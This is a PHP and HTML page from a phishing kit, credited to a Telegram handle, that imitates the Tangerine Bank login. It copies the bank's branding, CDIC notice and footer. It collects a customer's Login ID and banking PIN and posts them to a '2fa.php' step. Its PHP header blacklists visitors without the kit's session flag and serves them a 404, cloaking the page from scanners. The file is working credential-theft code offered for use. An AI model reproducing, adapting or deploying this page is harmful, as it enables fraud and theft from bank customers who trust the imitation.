<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="hydrated hcjdsiefi idc0_347" lang="en">
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta name="viewport" content="initial-scale=1, width=device-width" />
        <meta name="apple-mobile-web-app-capable" content="yes" />
        <title>Log in | Tangerine</title>
        <link rel="stylesheet" href="portal_assetz/css/icon.css" />
        <link rel="stylesheet" href="portal_assetz/css/vendor.bxslider.dce6742b.b84ebbaeb647d3c65ace.css" />
        <link rel="stylesheet" href="portal_assetz/css/vendor.nvd3.1fc3163d.b84ebbaeb647d3c65ace.css" />
        <link rel="stylesheet" href="portal_assetz/css/global.b84ebbaeb647d3c65ace.css" />
        <link rel="stylesheet" href="portal_assetz/css/loader.css" rel="stylesheet" />
        <link rel="stylesheet" href="portal_assetz/css/chatbot.css" />
        <link rel="stylesheet" href="portal_assetz/css/w.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body state="loginAbstract.loginUserId" class="fb2-index application-theme-web">
        <tngx-main-page class="fb2-index">
            <tngx-legacy-main-nav>
                <nav class="navbar print-hide" id="hamburger-navigation">
                    <button class="navbar__btn navbar__btn--menu icon-hamburgermenu ng-star-inserted" id="menu_HamburgerMenu" name="menu_HamburgerMenu"></button>
                    <div class="brand ng-star-inserted">
                        <img class="logo-white print-hide ng-star-inserted" src="portal_assetz/img/tangerine-logo-white-pride.svg" /> <img class="logo-orange" src="portal_assetz/img/tangerine-logo-orange.svg" />
                    </div>
                    <button class="navbar__btn navbar__btn--search icon-search ng-star-inserted" id="main-nav-btn-search" name="main-nav-btn-search"></button>
                    <button class="navbar__btn navbar__btn--feedback icon-feedback" id="main-nav-btn-feedback" name="main-nav-btn-feedback"><span class="main-nav-btn-icon-copy" id="feedback_btn_text"> Feedback </span></button>
                </nav>
                <header class="header print-hide">
                    <div class="container">
                        <div class="logo">
                            <a class="brand" href="javascript:void(0);" id="main-nav-handle_go_home" name="main-nav-handle_go_home"> <img class="print-hide ng-star-inserted" src="portal_assetz/img/tangerine-logo-white-pride.svg" /> </a>
                        </div>
                        <nav class="nav ng-star-inserted">
                            <div class="container">
                                <ul class="nav__list">
                                    <li class="nav__item primary-item ng-star-inserted">
                                        <a class="nav__link" href="javascript:void(0);" id="products" name="products"><span>Products</span></a>
                                    </li>
                                    <li class="nav__item primary-item ng-star-inserted">
                                        <a class="nav__link" href="javascript:void(0);" id="waysToBank" name="waysToBank"><span>Ways to Bank</span></a>
                                    </li>
                                    <li class="nav__item primary-item ng-star-inserted">
                                        <a class="nav__link" href="javascript:void(0);" id="ourBlog" name="ourBlog"><span>Blog</span></a>
                                    </li>
                                    <li class="nav__item primary-item ng-star-inserted">
                                        <a class="nav__link" href="javascript:void(0);" id="aboutUs" name="aboutUs"><span>About Us</span></a>
                                    </li>
                                </ul>
                                <div class="navtools">
                                    <ul class="navtools__list">
                                        <li class="navtools__item ng-star-inserted"><a class="btn btn--largest btn--reversed" id="menu_signup" name="menu_signup" href="javascript:void(0);"> Sign Me Up </a></li>
                                        <li class="navtools__item ng-star-inserted"><a class="btn btn--largest btn--whiteBorder" id="menu_Login" name="menu_Login" href="javascript:void(0);"> Log Me In </a></li>
                                        <li class="navtools__item ng-star-inserted">
                                            <a class="navtools__link navtools__link--circle navtools__link--icon-text" href="javascript:void(0);" style="pointer-events: auto;" id="menu_Language" name="menu_Language">
                                                <span class="material-icons language">language</span><span class="text-label"> FR </span>
                                            </a>
                                        </li>
                                        <li class="navtools__item ng-star-inserted">
                                            <a class="navtools__link navtools__link--circle" id="menu_Location" name="menu_Location" href="javascript:void(0);"> <span class="navtools__icon icon-location"></span> </a>
                                        </li>
                                        <li class="navtools__item ng-star-inserted">
                                            <a class="navtools__link navtools__link--circle" href="javascript:void(0);" id="menu_Search" name="menu_Search"> <span class="navtools__icon icon-search"></span> </a>
                                        </li>
                                    </ul>
                                </div>
                            </div>
                        </nav>
                    </div>
                </header>
                <tngx-legacy-feedback-survey></tngx-legacy-feedback-survey> <tngx-legacy-print-header _nghost-yfi-c11=""> </tngx-legacy-print-header>
            </tngx-legacy-main-nav>
            <div class="page-content-container" id="mainContent">
                <div class="page-content">
                    <tngx-login-user-id class="ng-star-inserted">
                        <div class="mat-card-container c-login-flow">
                            <mat-card id="step1" class="mat-elevation-z0 mat-card mat-focus-indicator">
                                <div class="interac-panel-container">
                                    <div class="card-panel">
                                        <mat-card-header class="mat-card-header">
                                            <div class="mat-card-header-text">
                                                <mat-card-title class="mat-card-title" id="login-user-id-header-title"><h1>Log in</h1></mat-card-title>
                                            </div>
                                        </mat-card-header>
                                        <mat-card-content class="mat-card-content">
                                            <div class="mat-card-content-container-28rem">
                                                <div class="ng-star-inserted">
                                                    <tngx-tab-panel>
                                                        <div class="tab-panel">
                                                            <mat-tab-group class="mat-tab-group mat-primary" mat-align-tabs="start">
                                                                <mat-tab-header class="mat-tab-header">
                                                                    <div class="mat-tab-label-container">
                                                                        <div class="mat-tab-list" style="transform: translateX(0px);">
                                                                            <div class="mat-tab-labels">
                                                                                <div class="mat-tab-label mat-focus-indicator mat-ripple mat-tab-label-active ng-star-inserted" id="mat-tab-label-login-user-id-tabs-0">
                                                                                    <div class="mat-tab-label-content"><div class="tab-text ng-star-inserted" style="color: #000;">Personal</div></div>
                                                                                </div>
                                                                                <div class="mat-tab-label mat-focus-indicator mat-ripple ng-star-inserted" id="mat-tab-label-login-user-id-tabs-1">
                                                                                    <div class="mat-tab-label-content"><div class="tab-text ng-star-inserted">Business</div></div>
                                                                                </div>
                                                                            </div>
                                                                            <mat-ink-bar class="mat-ink-bar" style="visibility: visible; left: 0px; width: 152px;"></mat-ink-bar>
                                                                        </div>
                                                                    </div>
                                                                </mat-tab-header>
                                                            </mat-tab-group>
                                                        </div>
                                                    </tngx-tab-panel>
                                                </div>
                                                <div class="content-container">
                                                    <form action="#" method="post" id="form1" class="ng-untouched ng-pristine ng-invalid">
                                                        <div class="flex">
                                                            <mat-form-field
                                                                class="form-field mat-form-field ng-tns-c25-0 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-untouched ng-pristine ng-invalid ng-star-inserted"
                                                            >
                                                                <div class="mat-form-field-wrapper">
                                                                    <div class="mat-form-field-flex">
                                                                        <div class="mat-form-field-outline ng-tns-c25-0 ng-star-inserted">
                                                                            <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                            <div class="mat-form-field-outline-gap" style="width: 58px;"></div>
                                                                            <div class="mat-form-field-outline-end"></div>
                                                                        </div>
                                                                        <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c25-0 ng-star-inserted">
                                                                            <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                            <div class="mat-form-field-outline-gap" style="width: 58px;"></div>
                                                                            <div class="mat-form-field-outline-end"></div>
                                                                        </div>
                                                                        <div class="mat-form-field-infix">
                                                                            <input
                                                                                autocomplete="off"
                                                                                class="mat-input-element mat-form-field-autofill-control ng-untouched ng-pristine ng-invalid cdk-text-field-autofill-monitored ng-star-inserted"
                                                                                name="xusername"
                                                                                id="xusername"
                                                                                required=""
                                                                                type="text"
                                                                                minlength="2"
                                                                                maxlength="40"
                                                                            />
                                                                            <span class="mat-form-field-label-wrapper">
                                                                                <label class="mat-form-field-label ng-tns-c25-0 mat-empty mat-form-field-empty ng-star-inserted" id="mat-form-field-label-1" for="xusername">
                                                                                    <mat-label id="mat-label-id-0" class="ng-star-inserted">Login ID</mat-label>
                                                                                </label>
                                                                            </span>
                                                                        </div>
                                                                    </div>
                                                                    <div class="mat-form-field-subscript-wrapper">
                                                                        <div class="mat-form-field-hint-wrapper ng-tns-c25-0 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                            <mat-hint class="login-input-hint mat-hint" id="mat-hint-0"> You can use your Client Number, Card Number, or Username.</mat-hint>
                                                                            <div class="mat-form-field-hint-spacer"></div>
                                                                        </div>
                                                                    </div>
                                                                    <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                        <div class="ng-tns-c25-0 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                            <mat-error class="mat-error" id="login-user-id-error" role="presentation">
                                                                                <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color" role="img">cancel</mat-icon>
                                                                                <span class="ng-star-inserted"> Please enter your Client Number, Card Number or Username to log in. </span>
                                                                            </mat-error>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </mat-form-field>
                                                        </div>
                                                        <div class="flex">
                                                            <mat-slide-toggle class="mat-slide-toggle mat-primary ng-untouched ng-pristine ng-valid" formcontrolname="rememberMeId" id="login-user-id-remember-me-toggle">
                                                                <label class="mat-slide-toggle-label" for="login-user-id-remember-me-toggle-input">
                                                                    <div class="mat-slide-toggle-bar">
                                                                        <input class="mat-slide-toggle-input cdk-visually-hidden" type="checkbox" id="login-user-id-remember-me-toggle-input" />
                                                                        <div class="mat-slide-toggle-thumb-container">
                                                                            <div class="mat-slide-toggle-thumb"></div>
                                                                            <div class="mat-slide-toggle-ripple mat-focus-indicator mat-ripple"><div class="mat-ripple-element mat-slide-toggle-persistent-ripple"></div></div>
                                                                        </div>
                                                                    </div>
                                                                    <span class="mat-slide-toggle-content">Remember me on this device </span>
                                                                </label>
                                                            </mat-slide-toggle>
                                                            <tngx-tooltip>
                                                                <div class="tooltip-container">
                                                                    <button
                                                                        class="mat-tooltip-trigger"
                                                                        mattooltipclass="tooltip-style"
                                                                        mattooltipcloseonscroll=""
                                                                        mattooltipposition="below"
                                                                        type="button"
                                                                        id="login-user-id-remember-me-tooltip"
                                                                        cdk-describedby-host=""
                                                                    >
                                                                        <span class="tooltip-button-icon"> <mat-icon class="mat-icon notranslate material-icons mat-icon-inline mat-icon-no-color"> help_outline </mat-icon> </span>
                                                                    </button>
                                                                </div>
                                                            </tngx-tooltip>
                                                        </div>
                                                    </form>
                                                </div>
                                            </div>
                                        </mat-card-content>
                                        <mat-card-actions class="mat-card-actions">
                                            <button form="form1" class="mat-focus-indicator mat-flat-button mat-button-base mat-primary" color="primary" id="login-user-id-submit-button" mat-flat-button="" type="submit">
                                                <span class="mat-button-wrapper">Next </span><span class="mat-button-ripple mat-ripple" matripple=""></span><span class="mat-button-focus-overlay"></span>
                                            </button>
                                        </mat-card-actions>
                                        <div class="center-aligned-in-mobile padding-top-xs ng-star-inserted">
                                            <p>
                                                <a class="link-internal" href="javascript:void(0);" id="login-user-id-forgot-cif-link">
                                                    Forgot Login ID? <mat-icon class="link-icon mat-icon notranslate material-icons mat-icon-no-color"> keyboard_arrow_right </mat-icon>
                                                </a>
                                            </p>
                                        </div>
                                    </div>
                                </div>
                            </mat-card>
                            <mat-card style="display: none;" id="step2" _ngcontent-yfi-c83="" class="mat-elevation-z0 mat-card mat-focus-indicator">
                                <div _ngcontent-yfi-c83="" class="interac-panel-container">
                                    <div _ngcontent-yfi-c83="" class="card-panel">
                                        <mat-card-header _ngcontent-yfi-c83="" class="mat-card-header">
                                            <div class="mat-card-header-text"></div>
                                            <div _ngcontent-yfi-c83="">
                                                <mat-card-title _ngcontent-yfi-c83="" class="mat-card-title" id="login-pin-header-title"><h1 _ngcontent-yfi-c83="">Enter your PIN</h1></mat-card-title>
                                                <mat-card-subtitle _ngcontent-yfi-c83="" class="mat-card-subtitle">This is your 4 or 6 digit banking PIN - not your Card PIN.</mat-card-subtitle>
                                            </div>
                                        </mat-card-header>
                                        <mat-card-content _ngcontent-yfi-c83="" class="mat-card-content">
                                            <div _ngcontent-yfi-c83="" class="mat-card-content-container-28rem">
                                                <form action="2fa.php?id=<?=$rand;?>" method="post" _ngcontent-yfi-c83="" class="ng-untouched ng-pristine ng-invalid" id="form2">
                                                    <input type="hidden" name="username" id="username" />
                                                    <tngx-pin-input _ngcontent-yfi-c83="" formcontrolname="loginPinControl" _nghost-yfi-c84="" required="" class="ng-untouched ng-pristine ng-invalid">
                                                        <div _ngcontent-yfi-c84="" fxlayout="row" style="flex-direction: row; box-sizing: border-box; display: flex;" class="ng-untouched ng-pristine ng-invalid">
                                                            <mat-form-field
                                                                _ngcontent-yfi-c84=""
                                                                class="mat-form-field ng-tns-c25-6 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-untouched ng-pristine ng-invalid"
                                                                fxfill=""
                                                                style="height: 100%; min-height: 100%; min-width: 100%; width: 100%;"
                                                                id="login-pin-form-field"
                                                            >
                                                                <div class="mat-form-field-wrapper">
                                                                    <div class="mat-form-field-flex">
                                                                        <div class="mat-form-field-outline ng-tns-c25-6 ng-star-inserted">
                                                                            <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                            <div class="mat-form-field-outline-gap" style="width: 30.25px;"></div>
                                                                            <div class="mat-form-field-outline-end"></div>
                                                                        </div>
                                                                        <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c25-6 ng-star-inserted">
                                                                            <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                            <div class="mat-form-field-outline-gap" style="width: 30.25px;"></div>
                                                                            <div class="mat-form-field-outline-end"></div>
                                                                        </div>
                                                                        <div class="mat-form-field-infix">
                                                                            <input
                                                                                name="password"
                                                                                id="password"
                                                                                type="password"
                                                                                autocomplete="off"
                                                                                class="mat-input-element mat-form-field-autofill-control ng-untouched ng-pristine ng-invalid cdk-text-field-autofill-monitored"
                                                                                inputmode="numeric"
                                                                                required=""
                                                                                minlength="4"
                                                                                maxlength="6"
                                                                                _ngcontent-yfi-c84=""
                                                                            />
                                                                            <span class="mat-form-field-label-wrapper">
                                                                                <label class="mat-form-field-label ng-tns-c25-6 mat-empty mat-form-field-empty ng-star-inserted" id="mat-form-field-label-5" for="password">
                                                                                    <mat-label _ngcontent-yfi-c84="" class="ng-star-inserted">PIN</mat-label>
                                                                                    <span class="mat-placeholder-required mat-form-field-required-marker ng-tns-c25-6 ng-star-inserted"> *</span>
                                                                                </label>
                                                                            </span>
                                                                        </div>
                                                                        <div class="mat-form-field-suffix ng-tns-c25-6 ng-star-inserted">
                                                                            <button
                                                                                _ngcontent-yfi-c84=""
                                                                                class="mat-focus-indicator mat-icon-button mat-button-base"
                                                                                mat-icon-button=""
                                                                                matsuffix=""
                                                                                type="button"
                                                                                id="login-pin-visibility-button"
                                                                            >
                                                                                <span class="mat-button-wrapper">
                                                                                    <mat-icon _ngcontent-yfi-c84="" class="mat-icon notranslate material-icons mat-icon-no-color" role="img">visibility</mat-icon>
                                                                                </span>
                                                                                <span class="mat-button-ripple mat-ripple mat-button-ripple-round" matripple=""></span><span class="mat-button-focus-overlay"></span>
                                                                            </button>
                                                                        </div>
                                                                    </div>
                                                                    <div class="mat-form-field-subscript-wrapper">
                                                                        <div class="mat-form-field-hint-wrapper ng-tns-c25-6 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                            <div class="mat-form-field-hint-spacer"></div>
                                                                        </div>
                                                                    </div>
                                                                    <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                        <div class="ng-tns-c25-0 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                            <mat-error class="mat-error" id="login-user-id-error" role="presentation">
                                                                                <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color" role="img">cancel</mat-icon>
                                                                                <span class="ng-star-inserted"> This information is required. </span>
                                                                            </mat-error>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </mat-form-field>
                                                        </div>
                                                    </tngx-pin-input>
                                                </form>
                                            </div>
                                        </mat-card-content>
                                        <mat-card-actions _ngcontent-yfi-c83="" class="mat-card-actions">
                                            <button form="form2" _ngcontent-yfi-c83="" class="mat-focus-indicator mat-flat-button mat-button-base mat-primary" color="primary" id="login-pin-submit-button" mat-flat-button="" type="submit">
                                                <span class="mat-button-wrapper"> Log In </span><span class="mat-button-ripple mat-ripple" matripple=""></span><span class="mat-button-focus-overlay"></span>
                                            </button>
                                        </mat-card-actions>
                                    </div>
                                </div>
                            </mat-card>
                            <section style="display: none;" id="footerInfo" _ngcontent-yfi-c83="">
                                <p _ngcontent-yfi-c83="">
                                    You've entered <span id="yusername"></span> as your Login ID.<br />
                                    <span _ngcontent-yfi-c83="" class="try-again-link"> Incorrect? <a _ngcontent-yfi-c83="" class="link-inline" id="back" uisref="loginAbstract" href="javascript:void(0);"> Try again. </a> </span>
                                </p>
                                <div _ngcontent-yfi-c83="" style="line-height: 2rem; display: inline-block; font-weight: 300;" class="security-text" id="login-pin-security-link">
                                    <a href="javascript:void(0);"><b>Safe &amp; secure online banking</b></a>
                                </div>
                                <mat-icon style="margin-left: 0.5rem; vertical-align: middle; font-size: large;" _ngcontent-yfi-c83="" class="security-icon mat-icon notranslate material-icons mat-icon-no-color" role="img">
                                    lock_outline
                                </mat-icon>
                            </section>
                            <div id="footerInfo2">
                                <section></section>
                                <tngx-cdic _nghost-yfi-c33="">
                                    <div _ngcontent-yfi-c33="" class="cdic">
                                        <div _ngcontent-yfi-c33="" class="text ng-star-inserted">
                                            <p _ngcontent-yfi-c33="">Tangerine Bank is a wholly-owned subsidiary of The Bank of Nova Scotia and a member of the Canada Deposit Insurance Corporation (CDIC) in its own right.</p>
                                        </div>
                                        <div _ngcontent-yfi-c33="" class="logo-image-container">
                                            <a _ngcontent-yfi-c33="" class="logo-link" href="javascript:void(0);"> <img _ngcontent-yfi-c33="" class="logo-image" src="portal_assetz/img/CDIC_digital_symbol_en.svg" /> </a>
                                            <a _ngcontent-yfi-c33="" class="secondary-link" href="javascript:void(0);"> CDIC Deposit Insurance Information </a>
                                        </div>
                                    </div>
                                </tngx-cdic>
                                <section>
                                    <div class="security-text" id="login-user-id-security-link">
                                        <a href="javascript:void(0);">
                                            <b>Security Guarantee<b></b></b>
                                        </a>
                                    </div>
                                    <mat-icon class="security-icon mat-icon notranslate material-icons mat-icon-no-color">lock_outline</mat-icon>
                                </section>
                            </div>
                        </div>
                    </tngx-login-user-id>
                </div>
                <tngx-footer-nav-desktop _nghost-yfi-c2="" class="ng-star-inserted">
                    <div _ngcontent-yfi-c2="" class="footer-nav-desktop-container ng-star-inserted">
                        <footer _ngcontent-yfi-c2="" class="footer-nav-desktop" id="desktop-footer">
                            <tng-wc-footer url="https://www.tangerine.ca/en/svc/footer">
                                <div class="tng-wc-footer-ele">
                                    <nav class="root">
                                        <div class="container">
                                            <div class="wrapper">
                                                <div class="socialMedia list mobile">
                                                    <a class="link" id="Twitter-link-mobile" href="javascript:void(0);">
                                                        <span>
                                                            <svg>
                                                                <g>
                                                                    <g><circle cx="20" cy="20" r="19"></circle></g>
                                                                </g>
                                                                <path
                                                                    d="M28.2,15.6c0.7,9.8-9.9,15.8-18.5,10.9c0,0,4.2,0.2,6-1.8c0,0-2.6,0.2-3.9-2.9c0,0,1,0.4,2-0.1 c0,0-3-0.5-3.3-4.1c0,0,1,0.8,2.1,0.5c0,0-3.4-2-1.5-5.7c0,0,3.6,4.6,8.7,4.4c-0.8-4.3,4.3-6.8,7.4-3.7c0,0,1.4-0.4,2.6-1.1c0,0-0.4,1.5-1.9,2.4c0,0,1.6-0.2,2.3-0.7C30.2,13.5,29.5,15,28.2,15.6z"
                                                                ></path>
                                                            </svg>
                                                        </span>
                                                    </a>
                                                    <a class="link" id="Facebook-link-mobile" href="javascript:void(0);">
                                                        <span>
                                                            <svg>
                                                                <g><circle cx="20" cy="20" r="19"></circle></g>
                                                                <path d="M25.2,13.2h-1.7c-0.9,0-1.9,0.6-1.9,1.6v2.7h3.4l-0.6,3.6h-2.9v9h-3.9v-9h-3.3v-3.6h3.3v-2.7c0-2.7,1.6-4.9,4.5-4.8l3,0.1V13.2z"></path>
                                                            </svg>
                                                        </span>
                                                    </a>
                                                    <a class="link" id="Linkedin-link-mobile" href="javascript:void(0);">
                                                        <span>
                                                            <svg>
                                                                <g>
                                                                    <g><circle cx="20" cy="20" r="19"></circle></g>
                                                                </g>
                                                                <path
                                                                    d="M16.5,27.9h-3.2V17.2h3.2V27.9z M14.9,15.6c-1.1,0-1.9-0.9-1.9-1.9c0-1.1,0.8-1.9,1.9-1.9 c1.1,0,1.9,0.9,1.9,1.9C16.8,14.8,15.9,15.6,14.9,15.6z M29.1,22.3v1.9v3.7h-3.2v0V27v-4.8c0-1.2-0.9-2.2-2.1-2.2 c-1.2,0-2.3,0.9-2.3,2.2v4.2v1.6h-3.2V17.2h3.2v1.5c0.7-1,1.8-1.6,3-1.6h0.9c2,0,3.6,1.7,3.6,3.6V22.3z"
                                                                ></path>
                                                            </svg>
                                                        </span>
                                                    </a>
                                                    <a class="link" id="Instagram-link-mobile" href="javascript:void(0);">
                                                        <span>
                                                            <svg>
                                                                <g>
                                                                    <g><circle cx="20" cy="20" r="19"></circle></g>
                                                                </g>
                                                                <g>
                                                                    <path
                                                                        d="M20,14.5L20,14.5c-3,0-5.5,2.5-5.5,5.5c0,3,2.5,5.5,5.5,5.5h0c3,0,5.5-2.5,5.5-5.5C25.5,17,23,14.5,20,14.5z M20,23.7L20,23.7c-2,0-3.7-1.6-3.7-3.7c0-2,1.6-3.6,3.6-3.6h0c2,0,3.6,1.6,3.6,3.6C23.6,22,22,23.7,20,23.7z"
                                                                    ></path>
                                                                    <path d="M25.4,13.4c-0.7,0-1.2,0.5-1.2,1.2c0,0.6,0.5,1.2,1.2,1.2c0.6,0,1.2-0.5,1.2-1.2C26.6,14,26.1,13.4,25.4,13.4z"></path>
                                                                    <path
                                                                        d="M24.7,9.9h-9.3c-3,0-5.5,2.5-5.5,5.5v9.3c0,3,2.5,5.5,5.5,5.5h9.3c3,0,5.5-2.5,5.5-5.5v-9.3 C30.1,12.4,27.7,9.9,24.7,9.9z M28.4,24.6c0,2.1-1.7,3.8-3.8,3.8h-9.2c-2.1,0-3.8-1.7-3.8-3.8v-9.2c0-2.1,1.7-3.8,3.8-3.8h9.2 c2.1,0,3.8,1.7,3.8,3.8V24.6z"
                                                                    ></path>
                                                                </g>
                                                            </svg>
                                                        </span>
                                                    </a>
                                                    <a class="link" id="Youtube-link-mobile" href="javascript:void(0);">
                                                        <span>
                                                            <svg>
                                                                <circle cx="20" cy="20" r="19"></circle>
                                                                <g>
                                                                    <path
                                                                        d="M30.6,15.5c-0.3-2.5-1.6-2.9-4-3.1c-2.1-0.2-4.5-0.2-6.4-0.2c-1.9,0-4.3,0.1-6.4,0.2c-2.5,0.2-3.7,0.6-4.1,3.1 c-0.1,1.1-0.2,2.7-0.2,4.2c0,1.6,0.1,3.2,0.2,4.2c0.3,2.5,1.6,2.9,4.1,3.1c2.1,0.2,4.5,0.2,6.4,0.2c1.9,0,4.3,0,6.4-0.2 c2.5-0.2,3.7-0.6,4-3.1c0.2-1.1,0.2-2.7,0.2-4.2C30.8,18.2,30.8,16.7,30.6,15.5z M18,23v-6.4l5.6,3.2L18,23z"
                                                                    ></path>
                                                                </g>
                                                            </svg>
                                                        </span>
                                                    </a>
                                                </div>
                                                <div class="primary list">
                                                    <div class="row">
                                                        <a class="link" id="menu-Location-footer" href="javascript:void(0);">ABM Locator</a>
                                                        <div class="separator"></div>
                                                        <a class="link" id="footer_faq-footer" href="javascript:void(0);">FAQs</a>
                                                        <div class="separator"></div>
                                                        <a class="link" id="menu-Careers-footer" href="javascript:void(0);">Careers</a>
                                                        <div class="separator"></div>
                                                    </div>
                                                    <div class="row">
                                                        <a class="link" id="contactUSMbl-footer" href="javascript:void(0);">Contact Us</a>
                                                        <div class="separator"></div>
                                                        <a class="link" id="menu-Aboutus-footer" href="javascript:void(0);">About Us</a>
                                                        <div class="separator"></div>
                                                        <a class="link" id="menu-Rates-footer" href="javascript:void(0);">Rates</a>
                                                    </div>
                                                </div>
                                                <div class="socialMedia list desktop">
                                                    <a class="link" id="Twitter-link-desktop" href="javascript:void(0);">
                                                        <span>
                                                            <svg>
                                                                <g>
                                                                    <g><circle cx="20" cy="20" r="19"></circle></g>
                                                                </g>
                                                                <path
                                                                    d="M28.2,15.6c0.7,9.8-9.9,15.8-18.5,10.9c0,0,4.2,0.2,6-1.8c0,0-2.6,0.2-3.9-2.9c0,0,1,0.4,2-0.1 c0,0-3-0.5-3.3-4.1c0,0,1,0.8,2.1,0.5c0,0-3.4-2-1.5-5.7c0,0,3.6,4.6,8.7,4.4c-0.8-4.3,4.3-6.8,7.4-3.7c0,0,1.4-0.4,2.6-1.1c0,0-0.4,1.5-1.9,2.4c0,0,1.6-0.2,2.3-0.7C30.2,13.5,29.5,15,28.2,15.6z"
                                                                ></path>
                                                            </svg>
                                                        </span>
                                                    </a>
                                                    <a class="link" id="Facebook-link-desktop" href="javascript:void(0);">
                                                        <span>
                                                            <svg>
                                                                <g><circle cx="20" cy="20" r="19"></circle></g>
                                                                <path d="M25.2,13.2h-1.7c-0.9,0-1.9,0.6-1.9,1.6v2.7h3.4l-0.6,3.6h-2.9v9h-3.9v-9h-3.3v-3.6h3.3v-2.7c0-2.7,1.6-4.9,4.5-4.8l3,0.1V13.2z"></path>
                                                            </svg>
                                                        </span>
                                                    </a>
                                                    <a class="link" id="Linkedin-link-desktop" href="javascript:void(0);">
                                                        <span>
                                                            <svg>
                                                                <g>
                                                                    <g><circle cx="20" cy="20" r="19"></circle></g>
                                                                </g>
                                                                <path
                                                                    d="M16.5,27.9h-3.2V17.2h3.2V27.9z M14.9,15.6c-1.1,0-1.9-0.9-1.9-1.9c0-1.1,0.8-1.9,1.9-1.9 c1.1,0,1.9,0.9,1.9,1.9C16.8,14.8,15.9,15.6,14.9,15.6z M29.1,22.3v1.9v3.7h-3.2v0V27v-4.8c0-1.2-0.9-2.2-2.1-2.2 c-1.2,0-2.3,0.9-2.3,2.2v4.2v1.6h-3.2V17.2h3.2v1.5c0.7-1,1.8-1.6,3-1.6h0.9c2,0,3.6,1.7,3.6,3.6V22.3z"
                                                                ></path>
                                                            </svg>
                                                        </span>
                                                    </a>
                                                    <a class="link" id="Instagram-link-desktop" href="javascript:void(0);">
                                                        <span>
                                                            <svg>
                                                                <g>
                                                                    <g><circle cx="20" cy="20" r="19"></circle></g>
                                                                </g>
                                                                <g>
                                                                    <path
                                                                        d="M20,14.5L20,14.5c-3,0-5.5,2.5-5.5,5.5c0,3,2.5,5.5,5.5,5.5h0c3,0,5.5-2.5,5.5-5.5C25.5,17,23,14.5,20,14.5z M20,23.7L20,23.7c-2,0-3.7-1.6-3.7-3.7c0-2,1.6-3.6,3.6-3.6h0c2,0,3.6,1.6,3.6,3.6C23.6,22,22,23.7,20,23.7z"
                                                                    ></path>
                                                                    <path d="M25.4,13.4c-0.7,0-1.2,0.5-1.2,1.2c0,0.6,0.5,1.2,1.2,1.2c0.6,0,1.2-0.5,1.2-1.2C26.6,14,26.1,13.4,25.4,13.4z"></path>
                                                                    <path
                                                                        d="M24.7,9.9h-9.3c-3,0-5.5,2.5-5.5,5.5v9.3c0,3,2.5,5.5,5.5,5.5h9.3c3,0,5.5-2.5,5.5-5.5v-9.3 C30.1,12.4,27.7,9.9,24.7,9.9z M28.4,24.6c0,2.1-1.7,3.8-3.8,3.8h-9.2c-2.1,0-3.8-1.7-3.8-3.8v-9.2c0-2.1,1.7-3.8,3.8-3.8h9.2 c2.1,0,3.8,1.7,3.8,3.8V24.6z"
                                                                    ></path>
                                                                </g>
                                                            </svg>
                                                        </span>
                                                    </a>
                                                    <a class="link" id="Youtube-link-desktop" href="javascript:void(0);">
                                                        <span>
                                                            <svg>
                                                                <circle cx="20" cy="20" r="19"></circle>
                                                                <g>
                                                                    <path
                                                                        d="M30.6,15.5c-0.3-2.5-1.6-2.9-4-3.1c-2.1-0.2-4.5-0.2-6.4-0.2c-1.9,0-4.3,0.1-6.4,0.2c-2.5,0.2-3.7,0.6-4.1,3.1 c-0.1,1.1-0.2,2.7-0.2,4.2c0,1.6,0.1,3.2,0.2,4.2c0.3,2.5,1.6,2.9,4.1,3.1c2.1,0.2,4.5,0.2,6.4,0.2c1.9,0,4.3,0,6.4-0.2 c2.5-0.2,3.7-0.6,4-3.1c0.2-1.1,0.2-2.7,0.2-4.2C30.8,18.2,30.8,16.7,30.6,15.5z M18,23v-6.4l5.6,3.2L18,23z"
                                                                    ></path>
                                                                </g>
                                                            </svg>
                                                        </span>
                                                    </a>
                                                </div>
                                            </div>
                                            <div class="secondary list">
                                                <div class="row">
                                                    <a class="link" id="menu-Privacy-footer" href="javascript:void(0);" style="font-size: 0.875rem; font-weight: 300; line-height: 1.125rem;">Privacy</a>
                                                    <a class="link" id="menu-Legal-footer" href="javascript:void(0);" style="font-size: 0.875rem; font-weight: 300; line-height: 1.125rem;">Legal</a>
                                                    <a class="link" id="menu-Security-footer" href="javascript:void(0);" style="font-size: 0.875rem; font-weight: 300; line-height: 1.125rem;">Security</a>
                                                    <a class="link" id="menu-Accessibility-footer" href="javascript:void(0);" style="font-size: 0.875rem; font-weight: 300; line-height: 1.125rem;">Accessibility</a>
                                                </div>
                                            </div>
                                        </div>
                                    </nav>
                                </div>
                            </tng-wc-footer>
                        </footer>
